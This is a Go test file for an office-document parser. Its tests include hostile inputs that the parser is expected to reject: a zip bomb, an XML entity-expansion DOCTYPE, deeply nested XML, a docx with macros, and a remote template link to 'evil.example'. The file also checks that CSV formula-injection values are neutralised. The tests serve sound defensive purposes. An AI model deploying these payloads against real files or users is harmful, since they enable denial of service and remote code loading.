package doc

import (
	"archive/zip"
	"bytes"
	"fmt"
	"io"
	"strings"
	"testing"

	"github.com/imranbru99/openwork-alternative-source-code/internal/value"
)

func pack(t *testing.T, files ...string) []byte {
	t.Helper()
	var b bytes.Buffer
	z := zip.NewWriter(&b)
	for i := 0; i < len(files); i += 2 {
		w, err := z.Create(files[i])
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, files[i+1])
	}
	if err := z.Close(); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

const wns = ` xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"`

func word(body string) []string {
	return []string{"word/document.xml", `<?xml version="1.0"?><w:document` + wns + `><w:body>` + body + `</w:body></w:document>`}
}

func book(sheet, extra string) []string {
	return []string{"xl/workbook.xml", `<workbook xmlns:r="r"><workbookPr` + extra + `/><sheets><sheet name="Costs" sheetId="1" r:id="rId1"/></sheets></workbook>`,
		"xl/_rels/workbook.xml.rels", `<Relationships><Relationship Id="rId1" Target="worksheets/s.xml"/></Relationships>`,
		"xl/sharedStrings.xml", `<sst><si><t>Total</t></si><si><r><t>Ri</t></r><r><t>ch</t></r><rPh><t>no</t></rPh></si></sst>`,
		"xl/styles.xml", `<styleSheet><numFmts><numFmt numFmtId="164" formatCode="[$-409]yyyy\-mm\-dd"/><numFmt numFmtId="165" formatCode="&quot;day&quot; 0.00"/></numFmts><cellStyleXfs><xf numFmtId="14"/></cellStyleXfs><cellXfs><xf numFmtId="0"/><xf numFmtId="164"/><xf numFmtId="165"/><xf numFmtId="14"/></cellXfs></styleSheet>`,
		"xl/worksheets/s.xml", `<worksheet><sheetData>` + sheet + `</sheetData></worksheet>`}
}

func read(t *testing.T, name string, b []byte) *Doc {
	t.Helper()
	d, err := Read(name, b)
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func TestSheet(t *testing.T) {
	d := read(t, "a.xlsx", pack(t, book(`<row r="3"><c r="B3" t="s"><v>0</v></c><c r="C3"><v>1234.5600000000001</v></c><c r="D3" s="1"><v>46000</v></c><c r="E3" s="2"><v>46000</v></c><c r="F3"><f>1+1</f><v>2</v></c><c r="G3"><f>NOW()</f></c><c r="H3" t="e"><v>#REF!</v></c><c r="I3" t="b"><v>1</v></c><c r="J3" t="s"><v>1</v></c><c r="K3" t="inlineStr"><is><t>in</t></is></c></row><row><c><v>1.234</v></c></row>`, "")...))
	want := "sheet Costs, cell B3 t Total|sheet Costs, cell C3 n 1234.56|sheet Costs, cell D3 d 2025-12-09|sheet Costs, cell E3 n 46000|sheet Costs, cell F3 n 2|sheet Costs, cell G3 ? ?|sheet Costs, cell H3 ? #REF!|sheet Costs, cell I3 t yes|sheet Costs, cell J3 t Rich|sheet Costs, cell K3 t in|sheet Costs, cell A4 n 1.234"
	got := []string{}
	p := &d.Parts[0]
	for _, r := range p.Rows {
		for _, c := range r.Cells {
			got = append(got, fmt.Sprintf("%s %c %s", p.At(r, c.Col), c.Kind, c.Text))
		}
	}
	if strings.Join(got, "|") != want {
		t.Errorf("%s", strings.Join(got, "\n"))
	}
	h := d.Find([]string{"total"}, Amount, value.Style{Decimal: ","})
	if len(h) != 1 || h[0].Text != "1234.56" || h[0].Doubt != "" {
		t.Errorf("%+v", h)
	}
	d = read(t, "a.xlsx", pack(t, book(`<row><c s="3"><v>0.5</v></c><c s="3"><v>1</v></c></row>`, ` date1904="1"`)...))
	if c := d.Parts[0].Rows[0].Cells; c[0].Kind != Number || c[1].Text != "1904-01-02" {
		t.Errorf("%+v", c)
	}
}

func TestExcelDays(t *testing.T) {
	for n, want := range map[string]string{"1": "1900-01-01", "59": "1900-02-28", "61": "1900-03-01", "45292": "2024-01-01", "45351": "2024-02-29"} {
		if got, _ := serial(n, false); got != want {
			t.Errorf("%s: %s", n, got)
		}
		if k, ok := toSerial(want); ok && fmt.Sprint(k) != n {
			t.Errorf("%s: %d", want, k)
		}
	}
}

func TestHostile(t *testing.T) {
	bomb := strings.Repeat("0", 170<<20)
	deep := strings.Repeat("<w:p>", 300) + strings.Repeat("</w:p>", 300)
	twice := append(word("<w:p/>"), word("<w:p/>")...)
	entity := word("")
	entity[1] = `<!DOCTYPE x [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;">]>` + entity[1]
	for name, c := range map[string]struct {
		file string
		b    []byte
		says string
	}{
		"zip bomb in a sheet":      {"a.xlsx", pack(t, book(`<row><c t="inlineStr"><is><t>`+bomb+`</t></is></c></row>`, "")...), "far more"},
		"zip bomb in a letter":     {"a.docx", pack(t, word("<w:p><w:r><w:t>"+bomb+"</w:t></w:r></w:p>")...), "far more"},
		"depth":                    {"a.docx", pack(t, word(deep)...), "far more"},
		"two parts with one name":  {"a.docx", pack(t, twice...), "twice"},
		"entities":                 {"a.docx", pack(t, entity...), "own signs"},
		"cut off":                  {"a.docx", pack(t, word("<w:p>")...)[:200], "not a readable"},
		"broken XML":               {"a.docx", pack(t, "word/document.xml", "<a><b></a>"), "damaged"},
		"another file":             {"a.xlsx", pack(t, word("")...), "not an Excel"},
		"text with another ending": {"a.pdf", []byte("hello"), "not a PDF"},
		"zero bytes in a text":     {"a.txt", []byte("a\x00b"), "not a text"},
		"old office":               {"a.xlsx", []byte("\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1rest"), "password"},
		"string that is not there": {"a.xlsx", pack(t, book(`<row><c t="s"><v>99</v></c></row>`, "")...), "damaged"},
		"program":                  {"a.exe", []byte("MZ"), "cannot be read"},
	} {
		if _, err := Read(c.file, c.b); err == nil || !strings.Contains(err.Error(), c.says) {
			t.Errorf("%s: %v", name, err)
		}
	}
	many := []string{}
	for i := range 5001 {
		many = append(many, fmt.Sprint(i), "")
	}
	if _, err := Read("a.docx", pack(t, many...)); err == nil {
		t.Error("5001 parts were accepted")
	}
	// strange references must neither crash nor make huge rows
	d := read(t, "a.xlsx", pack(t, book(`<row r="99999999"><c r="ZZZZZZ1"><v>1</v></c><c r="-1"><v>2</v></c></row>`, "")...))
	if r := d.Parts[0].Rows[0]; r.N != 1 || r.Cells[0].Col != 0 || r.Cells[1].Col != 1 {
		t.Errorf("%+v", r)
	}
}

func TestLetter(t *testing.T) {
	d := read(t, "a.docx", pack(t, append(word(`<w:p><w:r><w:t>Invoice no: </w:t></w:r><w:r><w:t>A-17</w:t></w:r><w:del><w:r><w:t>gone</w:t><w:delText>x</w:delText></w:r></w:del></w:p>
<w:tbl><w:tr><w:tc><w:p><w:r><w:t>Total</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>1.234,50 €</w:t></w:r></w:p></w:tc></w:tr></w:tbl><w:p><w:r><w:t>Bye</w:t></w:r></w:p>`), "word/header1.xml", `<w:hdr`+wns+`><w:p><w:r><w:t>Date: 4 May 2026</w:t></w:r></w:p></w:hdr>`)...))
	for _, c := range []struct{ label, kind, want, at string }{{"Invoice no", Word, "A-17", "paragraph 1"}, {"total", Amount, "1234.50", "table 1, row 1, column 2"}, {"Date", Date, "2026-05-04", "header or footer"}} {
		h := d.Find([]string{c.label}, c.kind, value.Style{})
		if len(h) != 1 || h[0].Text != c.want || h[0].At != c.at {
			t.Errorf("%s: %+v", c.label, h)
		}
	}
	if strings.Contains(d.Text(0), "gone") || !strings.Contains(d.Text(0), "Bye") {
		t.Error(d.Text(0))
	}
}

func TestFind(t *testing.T) {
	d := read(t, "a.txt", []byte("Subtotal   10,00\nTotal   12,00 EUR\nTotals follow\nInvoice number: 2026-004, second copy\nTotal due 12,00 EUR.\n\nName        City\nAda         Graz\n"))
	if h := d.Find([]string{"Total"}, Amount, value.Style{}); len(h) != 1 || h[0].Text != "12.00" || h[0].Unit != "EUR" || h[0].At != "line 2" {
		t.Errorf("%+v", h)
	}
	if h := d.Find([]string{"total due", "invoice number"}, Word, value.Style{}); len(h) != 2 || h[0].Text != "2026-004" {
		t.Errorf("%+v", h)
	}
	if h := d.Find([]string{"City"}, Words, value.Style{}); len(h) != 1 || h[0].Text != "Graz" {
		t.Errorf("%+v", h)
	}
	if at, ok := d.Quote("second  COPY"); !ok || at != "line 4" {
		t.Error(at, ok)
	}
	if _, ok := d.Quote("third copy"); ok {
		t.Error("found what is not there")
	}
	// letters that change their length in lower case must not shift the place
	d = read(t, "b.txt", []byte("İİİİ Betrag: 5,00\nالمجموع: 7.50 USD\n"))
	if h := d.Find([]string{"betrag"}, Amount, value.Style{}); len(h) != 1 || h[0].Text != "5.00" {
		t.Errorf("%+v", h)
	}
	if h := d.Find([]string{"المجموع"}, Amount, value.Style{}); len(h) != 1 || h[0].Text != "7.50" {
		t.Errorf("%+v", h)
	}
}

func TestEncodingsAndCSV(t *testing.T) {
	for name, b := range map[string][]byte{
		"UTF-16": {0xff, 0xfe, 'B', 0, 0xfc, 0, 'r', 0, 'o', 0, ';', 0, '1', 0, '\n', 0}, "Windows": []byte("B\xfcro;1\n"), "UTF-8": []byte("\ufeffBüro;1\n"),
	} {
		d := read(t, "a.csv", b)
		if c := d.Parts[0].Rows[0].Cells; len(c) != 2 || c[0].Text != "Büro" || c[1].Kind != Number {
			t.Errorf("%s: %+v", name, c)
		}
	}
	d := read(t, "a.csv", []byte("Name;Amount;Note\n\"Ada; B\";1,50;\"two\nlines\"\nCy;=1+1;x\n"))
	p := &d.Parts[0]
	if len(p.Rows) != 3 || p.Rows[1].Cells[0].Text != "Ada; B" || p.At(p.Rows[2], 1) != "line 4, column 2" || p.Rows[2].Cells[1].Doubt == "" {
		t.Errorf("%+v", p.Rows)
	}
	if d := read(t, "a.csv", []byte("")); len(d.Parts[0].Rows) != 0 {
		t.Error("rows out of nothing")
	}
}

func TestWrite(t *testing.T) {
	rows := [][]Out{{{Text: "File"}, {Text: "Sum"}, {Text: "Day"}}, {{Text: "=HYPERLINK(\"http://x\")", Link: "a b/c%231.pdf"}, {Text: "0.10", Kind: Number, Mark: true}, {Text: "2026-03-04", Kind: Day}}, {{Text: "<&\x01"}, {Text: "12345678901234567.89", Kind: Number}}, {{Text: "Sum"}, {Text: "0.10", Kind: Number, Sum: true}}}
	b, err := WriteXLSX([]OutSheet{{Name: "A/B: a name that is far too long for Excel", Rows: rows}})
	if err != nil {
		t.Fatal(err)
	}
	d := read(t, "a.xlsx", b)
	r := d.Parts[0].Rows
	if r[1].Cells[0].Text != "=HYPERLINK(\"http://x\")" || r[1].Cells[0].Kind != Text || r[1].Cells[1].Text != "0.1" || r[1].Cells[2].Text != "2026-03-04" || r[1].Cells[2].Kind != Day || r[2].Cells[0].Text != "<&" || r[2].Cells[1].Text != "12345678901234567.89" || r[3].Cells[1].Text != "0.1" {
		t.Errorf("%+v", r)
	}
	c, err := WriteCSV([][]Out{{{Text: "=1+1"}, {Text: "-5.00"}, {Text: "-x"}, {Text: "@a"}, {Text: "\t=1"}, {Text: "＝1"}}})
	if err != nil || string(c) != "\ufeff'=1+1,-5.00,'-x,'@a,'\t=1,'＝1\r\n" {
		t.Errorf("%q", c)
	}
}

func TestFill(t *testing.T) {
	get := func(s string) string {
		return map[string]string{"Name": "Ada <& Co>", "City": "Graz", "Empty": ""}[s]
	}
	in := pack(t, append(word(`<w:p><w:r><w:rPr><w:b/></w:rPr><w:t>Dear {{Na</w:t></w:r><w:r><w:t xml:space="preserve">me}} of </w:t></w:r><w:r><w:t>{{ City }}</w:t></w:r><w:r><w:t>, {{Empty}}bye {{Name}}</w:t></w:r></w:p><w:p><w:r><w:t>{{not</w:t></w:r></w:p><w:p><w:r><w:t>closed}}</w:t></w:r></w:p>`), "word/media/x.png", "PNG", "word/footer1.xml", `<w:ftr`+wns+`><w:p><w:r><w:t>{{City}}</w:t></w:r></w:p></w:ftr>`)...)
	g, err := Gaps("a.docx", in)
	if err != nil || strings.Join(g, ",") != "Name,City,Empty" {
		t.Fatal(g, err)
	}
	out, err := Fill("a.docx", in, get)
	if err != nil {
		t.Fatal(err)
	}
	if s := read(t, "a.docx", out).Text(0); s != "Dear Ada <& Co> of Graz, bye Ada <& Co>\n{{not\nclosed}}\nGraz\n" {
		t.Errorf("%q", s)
	}
	if txt, _ := Fill("a.txt", []byte("Hi {{Name}}, {{City}}"), get); string(txt) != "Hi Ada <& Co>, Graz" {
		t.Errorf("%q", txt)
	}
	for name, extra := range map[string][]string{
		"macros":          {"word/vbaProject.bin", "x"},
		"remote template": {"word/_rels/settings.xml.rels", `<Relationships><Relationship Id="a" Type="http://x/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>`},
	} {
		if _, err := Fill("a.docx", pack(t, append(word("<w:p/>"), extra...)...), get); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

func FuzzRead(f *testing.F) {
	f.Add(uint8(0), []byte("a;b\n1;2\n"))
	f.Add(uint8(1), []byte("Total: 5,00\n"))
	f.Add(uint8(2), []byte("%PDF-1.4\n"))
	f.Fuzz(func(_ *testing.T, k uint8, b []byte) {
		d, err := Read("a"+[]string{".csv", ".txt", ".pdf", ".docx", ".xlsx"}[k%5], b)
		if err == nil {
			d.Find([]string{"total", "a"}, Amount, value.Style{})
			d.Dates(value.Style{})
		}
	})
}
